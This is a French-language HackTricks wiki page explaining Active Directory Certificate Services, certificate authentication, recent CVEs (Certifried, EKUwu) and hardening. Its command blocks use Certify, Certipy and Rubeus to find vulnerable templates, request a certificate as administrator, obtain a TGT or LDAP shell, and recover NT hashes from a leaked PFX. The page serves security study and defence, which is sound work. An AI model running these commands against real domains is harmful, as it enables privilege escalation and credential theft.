# <span class="translation-source-anchor" id="ad-certificates"></span>Certificats AD

{{#include ../../banners/hacktricks-training.md}}

## Introduction

### <span class="translation-source-anchor" id="components-of-a-certificate"></span>Composants d’un certificat

- Le **sujet** du certificat désigne son propriétaire.
- Une **clé publique** est associée à une clé privée afin de relier le certificat à son propriétaire légitime.
- La **période de validité**, définie par les dates **NotBefore** et **NotAfter** , indique la durée pendant laquelle le certificat est valide.
- Un **numéro de série** unique, fourni par l’autorité de certification (CA), identifie chaque certificat.
- L’**émetteur** désigne la CA qui a émis le certificat.
- **SubjectAlternativeName** permet d’ajouter des noms au sujet, offrant ainsi davantage de souplesse pour son identification.
- Les **contraintes de base** indiquent si le certificat est destiné à une CA ou à une entité finale, et définissent les restrictions d’utilisation.
- Les **utilisations étendues de clé (EKU)** précisent les usages du certificat, comme la signature de code ou le chiffrement des e-mails, au moyen d’identificateurs d’objet (OID).
- L’**algorithme de signature** spécifie la méthode utilisée pour signer le certificat.
- La **signature**, créée à l’aide de la clé privée de l’émetteur, garantit l’authenticité du certificat.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="special-considerations"></span>Considérations particulières

- Les **noms alternatifs du sujet (SAN)** permettent à un certificat de s’appliquer à plusieurs identités, ce qui est essentiel pour les serveurs hébergeant plusieurs domaines. Des processus d’émission sécurisés sont indispensables pour éviter les risques d’usurpation d’identité par des attaquants qui manipulent la spécification SAN.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-authorities-cas-in-active-directory-ad"></span>Autorités de certification (CA) dans Active Directory (AD)

AD CS reconnaît les certificats de CA dans une forêt AD au moyen de conteneurs dédiés, chacun ayant un rôle particulier :<sup>[[4]](#references)</sup>

- Le conteneur **Certification Authorities** contient les certificats des CA racines approuvées.
- Le conteneur **Enrolment Services** décrit les CA d’entreprise et leurs modèles de certificats.
- L’objet **NTAuthCertificates** contient les certificats de CA autorisés pour l’authentification AD.
- Le conteneur **AIA (Authority Information Access)** facilite la validation de la chaîne de certificats grâce aux certificats intermédiaires et aux certificats de CA croisée.

### <span class="translation-source-anchor" id="certificate-acquisition-client-certificate-request-flow"></span>Obtention d’un certificat : flux de demande de certificat client

1. Le processus de demande commence lorsque les clients recherchent une CA d’entreprise.
2. Une CSR est créée après la génération d’une paire de clés publique-privée ; elle contient une clé publique et d’autres informations.
3. L’AC évalue la demande de signature de certificat (CSR) en fonction des modèles de certificats disponibles et délivre le certificat selon les autorisations du modèle.
4. Après approbation, l’AC signe le certificat avec sa clé privée et le renvoie au client.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-templates"></span>Modèles de certificats

Définis dans AD, ces modèles décrivent les paramètres et les autorisations liés à la délivrance des certificats, notamment les EKU autorisées et les droits d’inscription ou de modification, essentiels à la gestion de l’accès aux services de certificats.<sup>[[4]](#references)</sup>

**La version du schéma du modèle est importante.** Les modèles **v1** hérités (par exemple, le modèle intégré **WebServer** ) ne disposent pas de plusieurs mécanismes modernes de contrôle. Les recherches sur **ESC15/EKUwu** ont montré que, sur les **modèles v1**, un demandeur peut intégrer dans la CSR des **stratégies d’application/EKU** qui sont **privilégiées par rapport aux** EKU configurées dans le modèle, permettant ainsi d’obtenir des certificats d’authentification client, d’agent d’inscription, ou de signature de code avec de simples droits d’inscription. Privilégiez les **modèles v2/v3**, supprimez ou remplacez les modèles v1 par défaut et limitez strictement les EKU à l’usage prévu.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="certificate-enrollment"></span>Inscription des certificats

Le processus d’inscription des certificats est lancé par un administrateur qui **crée un modèle de certificat**, ensuite **publié** par une autorité de certification (AC) d’entreprise. Le modèle devient ainsi disponible pour l’inscription des clients. Pour ce faire, il faut ajouter son nom au champ `certificatetemplates` d’un objet Active Directory.<sup>[[4]](#references)</sup>

Pour qu’un client puisse demander un certificat, il faut lui accorder des **droits d’inscription** . Ces droits sont définis par les descripteurs de sécurité du modèle de certificat et de l’AC d’entreprise elle-même. Les autorisations doivent être accordées aux deux endroits pour que la demande aboutisse.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="template-enrollment-rights"></span>Droits d’inscription au modèle

Ces droits sont définis au moyen d’entrées de contrôle d’accès (ACE), qui précisent des autorisations telles que :<sup>[[4]](#references)</sup>

- Les droits **Certificate-Enrollment** et **Certificate-AutoEnrollment** , chacun associé à un GUID spécifique.
- **ExtendedRights**, qui accordent l’ensemble des autorisations étendues.
- **FullControl/GenericAll**, qui donnent un contrôle total sur le modèle.

### <span class="translation-source-anchor" id="enterprise-ca-enrollment-rights"></span>Droits d’inscription auprès de l’AC d’entreprise

Les droits de l’AC sont définis dans son descripteur de sécurité, accessible depuis la console de gestion de l’autorité de certification. Certains paramètres permettent même à des utilisateurs disposant de faibles privilèges d’y accéder à distance, ce qui peut poser un problème de sécurité.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="additional-issuance-controls"></span>Contrôles supplémentaires de délivrance

Certains contrôles peuvent s’appliquer, par exemple :<sup>[[4]](#references)</sup>

- **Approbation du responsable** : les demandes restent en attente jusqu’à leur approbation par un responsable des certificats.
- **Agents d’inscription et signatures autorisées** : précisent le nombre de signatures requises sur une CSR et les OID de stratégie d’application nécessaires.

### <span class="translation-source-anchor" id="methods-to-request-certificates"></span>Méthodes de demande de certificats

Les certificats peuvent être demandés via :<sup>[[4]](#references)</sup>

1. **Windows Client Certificate Enrollment Protocol** (MS-WCCE), à l’aide d’interfaces DCOM.
2. **ICertPassage Remote Protocol** (MS-ICPR), via des canaux nommés ou TCP/IP.
3. L’**interface web d’inscription des certificats**, avec le rôle d’inscription web de l’autorité de certification installé.
4. Le **Certificate Enrollment Service** (CES), conjointement avec le service Certificate Enrollment Policy (CEP).
5. Le **Network Device Enrollment Service** (NDES) pour les périphériques réseau, à l’aide du Simple Certificate Enrollment Protocol (SCEP).

Les utilisateurs Windows peuvent également demander des certificats via l’interface graphique (`certmgr.msc` ou `certlm.msc`) ou des outils en ligne de commande (`certreq.exe` ou la commande `Get-Certificate` de PowerShell).

```bash
# Example of requesting a certificate using PowerShell
Get-Certificate -Template "User" -CertStoreLocation "cert:\\CurrentUser\\My"
```

## <span class="translation-source-anchor" id="certificate-authentication"></span>Authentification par certificat

Active Directory (AD) prend en charge l’authentification par certificat, principalement au moyen des protocoles **Kerberos** et **Secure Channel (Schannel)** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="kerberos-authentication-process"></span>Processus d’authentification Kerberos

Dans le processus d’authentification Kerberos, la demande de Ticket Granting Ticket (TGT) d’un utilisateur est signée à l’aide de la **clé privée** de son certificat. Le contrôleur de domaine soumet cette demande à plusieurs validations, notamment la **validité** du certificat, son **chemin** et son **état de révocation**. Les validations comprennent également la vérification de la provenance du certificat auprès d’une source de confiance et la confirmation de la présence de l’émetteur dans le **magasin de certificats NTAUTH**. Si les validations réussissent, un TGT est délivré. L’objet **`NTAuthCertificates`** dans AD, situé à l’adresse suivante :

```bash
CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<domain>,DC=<com>
```

est essentiel pour établir la confiance nécessaire à l’authentification par certificat.<sup>[[4]](#references)</sup>

Depuis le déploiement de **KB5014754** , l’authentification moderne Kerberos par certificat repose surtout sur la **robustesse de la correspondance**, et pas seulement sur les EKU.<sup>[[2]](#references)</sup> Dans les forêts renforcées :

- Un certificat contenant uniquement un **SAN UPN/DNS** peut ne plus suffire pour ouvrir une session.
- Le KDC privilégie une **liaison forte**, généralement l’**extension de sécurité SID** (`1.3.6.1.4.1.311.25.2`) ou une correspondance explicite forte dans `altSecurityIdentities`.
- Si le certificat ne comporte pas de correspondance forte, les contrôleurs de domaine consignent l’événement **Kdcsvc Event ID 39/41** en mode de compatibilité et refusent l’authentification en mode d’application.
- Dans les chemins d’attaque mixtes, **ESC9/ESC16** sont importants, car ils suppriment l’extension SID des certificats délivrés ; les opérateurs s’appuient alors sur des correspondances explicites ou des formats d’URL SID dans le SAN lorsque le chemin d’attaque le permet.

### <span class="translation-source-anchor" id="secure-channel-schannel-authentication"></span>Authentification Secure Channel (Schannel)

Schannel permet d’établir des connexions TLS/SSL sécurisées. Lors de la négociation, le client présente un certificat qui, s’il est validé avec succès, autorise l’accès.<sup>[[5]](#references)</sup> La correspondance entre un certificat et un compte AD peut faire appel à la fonction **S4U2Self** de Kerberos ou au **nom alternatif du sujet (SAN)** du certificat, entre autres méthodes.<sup>[[4]](#references)</sup>

Schannel constitue également la solution de repli pratique lorsque **PKINIT** n’est pas disponible. Par exemple, si un contrôleur de domaine ne possède pas de certificat **Smart Card Logon** approprié, les outils `certipy auth`/PKINIT peuvent échouer à obtenir un TGT, mais le même certificat peut tout de même être utilisable pour l’authentification et les opérations LDAP via **LDAPS** ou **LDAP StartTLS** .

### <span class="translation-source-anchor" id="ad-certificate-services-enumeration"></span>Énumération des services de certificats AD

Les services de certificats d’AD peuvent être énumérés au moyen de requêtes LDAP, révélant des informations sur les **autorités de certification d’entreprise (CA)** et leur configuration. Cette fonctionnalité est accessible à tout utilisateur authentifié sur le domaine, sans privilèges particuliers.<sup>[[4]](#references)</sup> Des outils comme **[Certify](https://github.com/GhostPack/Certify)** et **[Certipy](https://github.com/ly4k/Certipy)** sont utilisés pour l’énumération et l’évaluation des vulnérabilités dans les environnements AD CS.<sup>[[6]](#references)</sup>

Les commandes permettant d’utiliser ces outils comprennent :

```bash
# Enumerate trusted root CA certificates, Enterprise CAs, and web endpoints
Certify.exe cas

# Identify vulnerable templates and dump relevant permissions
Certify.exe find /vulnerable
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /showAdmins

# Certipy 5.x enumeration focused on enabled/vulnerable templates
certipy find -enabled -vulnerable -hide-admins -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Save JSON/CSV output for offline review or BloodHound correlation
certipy find -json -output corp_adcs -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Request a certificate over the Web Enrollment endpoint or DCOM/RPC
certipy req -web -ca corp-CA -target ca.corp.local -template WebServer -upn john@corp.local -dns www.corp.local
certipy req -ca corp-CA -target ca.corp.local -template User -upn administrator@corp.local -sid S-1-5-21-...-500

# Use the issued certificate either for PKINIT or directly for LDAP Schannel auth
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -ldap-shell

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

### <span class="translation-source-anchor" id="certify-enumeration-flags-and-pkinit-with-rubeus"></span>Options d’énumération de Certify et PKINIT avec Rubeus

Les variantes de commande Certify suivantes conservent leurs filtres et options de sortie respectifs.<sup>[[6]](#references)</sup>

```bash
# Enumerate trusted root CA certificates, Enterprise CAs and HTTP enrollment endpoints
# Useful flags: /domain, /path, /hideAdmins, /showAllPermissions, /skipWebServiceChecks
Certify.exe cas [/ca:SERVER\ca-name | /domain:domain.local | /path:CN=Configuration,DC=domain,DC=local] [/hideAdmins] [/showAllPermissions] [/skipWebServiceChecks]

# Identify vulnerable certificate templates and filter for common abuse cases
Certify.exe find
Certify.exe find /vulnerable [/currentuser]
Certify.exe find /enrolleeSuppliesSubject   # ESC1 candidates (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)
Certify.exe find /clientauth                # templates with client-auth EKU
Certify.exe find /showAllPermissions        # include template ACLs in output
Certify.exe find /json /outfile:C:\Temp\adcs.json

# Enumerate PKI object ACLs (Enterprise PKI container, templates, OIDs) – useful for ESC4/ESC7 discovery
Certify.exe pkiobjects [/domain:domain.local] [/showAdmins]

# Use Certipy for enumeration and identifying vulnerable templates
certipy find -vulnerable -u john@corp.local -p Passw0rd -dc-ip 172.16.126.128

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

Rubeus peut également utiliser un certificat PFX protégé par mot de passe pour l’authentification PKINIT et demander un TGT. L’option facultative `/getcredentials` demande un ticket de service U2U et tente de récupérer le hachage NT du compte :<sup>[[7]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:<USER> /certificate:C:\temp\leaked.pfx /password:<PFX_PASSWORD> /getcredentials /ptt
```

Pour les abus de modèles et d’autorités de certification propres aux ESC, consultez [Élévation de privilèges de domaine via AD CS](ad-certificates/domain-escalation.md).

---

## <span class="translation-source-anchor" id="recent-vulnerabilities--security-updates-2022-2025"></span>Vulnérabilités récentes et mises à jour de sécurité (2022-2025)

| Année | ID / Nom | Impact | Points clés à retenir |
|------|-----------|--------|----------------|
| 2022 | **CVE-2022-26923** – « Certifried » / ESC6 | *Élévation de privilèges* par usurpation de certificats de compte machine pendant PKINIT. | Le correctif est inclus dans les mises à jour de sécurité du **10 mai 2022** . Des contrôles d’audit et de mappage fort ont été introduits avec **KB5014754** ; les environnements devraient désormais être en mode *Application complète* .  |
| 2023 | **CVE-2023-35350 / 35351** | *Exécution de code à distance* dans les rôles AD CS Web Enrollment (certsrv) et CES. | Les PoC publiques sont rares, mais les composants IIS vulnérables sont souvent exposés en interne. Correctif publié lors du Patch Tuesday de **juillet 2023** .  |
| 2024 | **CVE-2024-49019** – « EKUwu » / ESC15 | Sur les **modèles v1**, un demandeur disposant de droits d’inscription peut intégrer des **stratégies d’application/EKU** dans la CSR, lesquelles prévalent sur les EKU du modèle et permettent de produire des certificats d’authentification client, d’agent d’inscription ou de signature de code. | Correctif publié le **12 novembre 2024**. Remplacez les modèles v1 ou créez des modèles qui les remplacent (par exemple, le modèle WebServer par défaut), limitez les EKU à leur usage prévu et restreignez les droits d’inscription. |

### <span class="translation-source-anchor" id="microsoft-hardening-timeline-kb5014754"></span>Chronologie du renforcement de Microsoft (KB5014754)

Microsoft a instauré un déploiement en trois phases (Compatibilité → Audit → Application) pour abandonner les associations implicites faibles dans l’authentification par certificat Kerberos. Depuis le **11 février 2025**, les contrôleurs de domaine passent automatiquement en **application complète** si la valeur de registre `StrongCertificateBindingEnforcement` n’est pas définie. Microsoft a ensuite modifié le calendrier afin que le retour au mode de compatibilité reste possible jusqu’à la mise à jour de sécurité du **9 septembre 2025** .<sup>[[2]](#references)</sup> Les administrateurs doivent :

1. Appliquer les correctifs à tous les contrôleurs de domaine et serveurs AD CS (mai 2022 ou version ultérieure).
2. Surveiller les événements ID 39/41 pour détecter les associations faibles pendant la phase d’*audit* .
3. Réémettre les certificats d’authentification client avec la nouvelle **extension SID** ou configurer des associations manuelles fortes avant que l’application ne bloque les associations faibles.

### <span class="translation-source-anchor" id="operator-notes-for-hardened-forests"></span>Notes à l’intention des opérateurs pour les forêts renforcées

- **ESC1/ESC6 ne constituent plus à eux seuls toute l’histoire** dans les environnements 2025 et ultérieurs. Si vous demandez un certificat pour un autre principal, vous avez généralement aussi besoin d’un élément d’association forte, comme l’extension SID ou une association explicite.
- **ESC15 (EKUwu)** est surtout utile dans les environnements non corrigés, car il transforme des modèles **v1** inoffensifs, tels que **WebServer** , en certificats capables d’authentification ou d’agir comme agents d’inscription, en injectant des **stratégies d’application**. Kerberos PKINIT continue d’évaluer les EKU, mais **LDAP Schannel** tient également compte des stratégies d’application, ce qui maintient la pertinence des abus fondés sur LDAP.<sup>[[1]](#references)</sup>
- **ESC16** est un paramètre qui s’applique à toute l’autorité de certification : si celle-ci désactive globalement l’extension de sécurité SID, chaque certificat émis revient à un comportement d’association plus faible, à moins que la chaîne d’attaque n’injecte un SID dans un autre format pris en charge.
- **Les droits ESC7 sont distincts :** une attribution de `ManageCA` à une autorité de certification peut autoriser la modification de paramètres tels que `EDITF_ATTRIBUTESUBJECTALTNAME2` (ESC6), tandis que `ManageCertificates` régit l’approbation des demandes. Un refus explicite des droits de gestion des certificats peut bloquer cette voie d’approbation, même si une autorisation est également présente ; évaluez la liste de contrôle d’accès effective de l’autorité de certification avant de combiner paramètres et modèles. Voir [l’évaluation de la liste de contrôle d’accès des autorités de certification par Microsoft](https://learn.microsoft.com/en-us/defender-for-identity/security-assessment-edit-vulnerable-ca-setting).

---

## <span class="translation-source-anchor" id="detection--hardening-enhancements"></span>Améliorations de la détection et du renforcement

* **Le capteur AD CS de Defender for Identity (2023-2024)** présente désormais des évaluations de la posture pour ESC1-ESC8/ESC11 et génère des alertes en temps réel, telles que *« Émission d’un certificat de contrôleur de domaine pour un appareil qui n’est pas un contrôleur de domaine »* (ESC8) et *« Empêcher l’inscription de certificats avec des stratégies d’application arbitraires »* (ESC15). Déployez des capteurs sur tous les serveurs AD CS pour bénéficier de ces détections.<sup>[[3]](#references)</sup>
* Désactivez l’option **« Fournir dans la demande »** sur tous les modèles ou limitez-la strictement ; privilégiez les valeurs SAN/EKU définies explicitement.
* Supprimez **Any Purpose** ou **No EKU** des modèles, sauf nécessité absolue (permet de remédier aux scénarios ESC2).
* Exigez l’**approbation du responsable** ou des processus dédiés d’agent d’inscription pour les modèles sensibles (par exemple, WebServer / CodeSigning).
* Limitez l’inscription web (`certsrv`) et les points de terminaison CES/NDES aux réseaux de confiance ou placez-les derrière une authentification par certificat client.
* Appliquez le chiffrement de l’inscription RPC (`certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST`) pour atténuer ESC11 (relais RPC). L’indicateur est **activé par défaut**, mais il est souvent désactivé pour les anciens clients, ce qui réintroduit le risque de relais.
* Sécurisez les **points de terminaison d’inscription basés sur IIS** (CES/Certsrv) : désactivez NTLM lorsque c’est possible ou exigez HTTPS + Extended Protection pour bloquer les relais ESC8.

Évaluez ESC11 sur l’hôte qui exécute l’AC, qui peut être un serveur membre du domaine plutôt qu’un contrôleur de domaine. Lisez le `InterfaceFlags` de l’AC active sous `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration` ; une valeur illisible ou manquante donne un résultat inconnu, et ne prouve pas que le chiffrement RPC est désactivé. Un bit `IF_ENFORCEENCRYPTICERTREQUEST` non défini est un indice de configuration qui nécessite encore un point de terminaison RPC d’inscription accessible, des identifiants pouvant être contraints et un modèle de certificat exploitable. Pour ESC8, un défi NTLM HTTP ne suffit pas à lui seul : confirmez qu’un point de terminaison d’inscription fonctionnel existe.

---

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [EKUwu : pas simplement un autre ESC d’AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [2] [KB5014754 : modifications de l’authentification par certificat sur les contrôleurs de domaine Windows](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [3] [Évaluations de la posture de sécurité des certificats - Microsoft Defender for Identity](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates)
- [4] [Certified Pre-Owned : abus des services de certificats Active Directory](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)
- [5] [Qu’est-ce que l’authentification client SSL/TLS et comment fonctionne-t-elle ?](https://comodosslstore.com/blog/what-is-ssl-tls-client-authentication-how-does-it-work.html)
- [6] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [7] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)

{{#include ../../banners/hacktricks-training.md}}
